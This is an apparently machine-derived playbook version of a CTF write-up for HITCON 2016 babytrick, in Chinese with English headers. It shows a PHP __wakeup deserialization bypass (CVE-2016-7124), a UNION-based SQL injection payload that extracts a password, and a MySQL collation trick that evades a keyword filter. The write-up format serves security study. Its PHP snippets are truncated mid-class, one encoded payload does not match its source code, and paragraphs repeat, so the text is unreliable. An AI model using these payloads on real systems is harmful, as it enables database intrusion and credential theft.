# Hitcon-2016-babytrick

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4FC8E6C54282A6B9`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: Unserialization/hitcon-2016-babytrick/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/hitcon-2016-babytrick/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

该 CVE 简单说就是当序列化字符串中，如果表示对象属性个数的值大于真实的属性个数时就会跳过 wakeup 的执行。

## Concept

该 CVE 简单说就是当序列化字符串中，如果表示对象属性个数的值大于真实的属性个数时就会跳过 wakeup 的执行。

## Objective

Reproduce the documented solution for Hitcon-2016-babytrick and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- CVE-2016-7124
- 字符差异绕过限制
- 字符差异绕过限制 (command 2)

## Phases

### analysis: CVE-2016-7124

该 CVE 简单说就是当序列化字符串中，如果表示对象属性个数的值大于真实的属性个数时就会跳过 wakeup 的执行。

```php
method = $method;
        $this->args = $args;
    }
}

$sql = array("a' union select password,1,1 from users where username='orange'%23");
$pass = new HITCON("show", $sql);
echo urlencode(serialize($pass));
# O%3A6%3A%22HITCON%22%3A3%3A%7Bs%3A14%3A%22%00HITCON%00method%22%3Bs%3A4%3A%22show%22%3Bs%3A12%3A%22%00HITCON%00args%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A79%3A%22orange%27+union+select+password%2C1%2C1+from+users+where+username%3D%27orange%27+limit+1%2C1%23%22%3B%7Ds%3A12%3A%22%00HITCON%00conn%22%3Bi%3A0%3B%7D

# 还需将属性数量增加以绕过 __wakeup 函数，%3A3%3A 中的 3 改大即可
```

### analysis: 字符差异绕过限制

得到密码后进行下一步 SQL 注入，但是发现有如下限制 猪猪侠提到过这样的 tip（MySQL 官方文档也有类似的话）： MYSQL 中 utf8_unicode_ci 和 utf8_general_ci 两种编码格式, utf8_general_ci不区分大小写, Ä = A, Ö = O, Ü = U 这三种条件都成立, 对于utf8_general_ci下面的等式成立：ß = s ，但是，对于utf8_unicode_ci下面等式才成立：ß = ss 。 因此可以利用 Ä 替换 A 来绕过过滤。

```php
mysqli_query($this->conn, "SET names utf8");
...
if ( $username == 'orange' || stripos($sql, 'orange') != false ) {
    $this->__die("Orange is so shy. He do not want to see you.");
}
```

### analysis: 字符差异绕过限制 (command 2)

得到密码后进行下一步 SQL 注入，但是发现有如下限制 猪猪侠提到过这样的 tip（MySQL 官方文档也有类似的话）： MYSQL 中 utf8_unicode_ci 和 utf8_general_ci 两种编码格式, utf8_general_ci不区分大小写, Ä = A, Ö = O, Ü = U 这三种条件都成立, 对于utf8_general_ci下面的等式成立：ß = s ，但是，对于utf8_unicode_ci下面等式才成立：ß = ss 。 因此可以利用 Ä 替换 A 来绕过过滤。

```php
method = $method;
        $this->args = $args;
    }
}
 
$user['username'] = 'ORÄNGE';
$user['password'] = 'babytrick1234';
$data = new HITCON('login', $user);
echo urlencode(serialize($data));
# O%3A6%3A%22HITCON%22%3A3%3A%7Bs%3A14%3A%22%00HITCON%00method%22%3Bs%3A5%3A%22login%22%3Bs%3A12%3A%22%00HITCON%00args%22%3Ba%3A2%3A%7Bs%3A8%3A%22username%22%3Bs%3A7%3A%22OR%C3%84NGE%22%3Bs%3A8%3A%22password%22%3Bs%3A13%3A%22babytrick1234%22%3B%7Ds%3A12%3A%22%00HITCON%00conn%22%3BN%3B%7D%
```

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `Unserialization/hitcon-2016-babytrick/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/hitcon-2016-babytrick/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
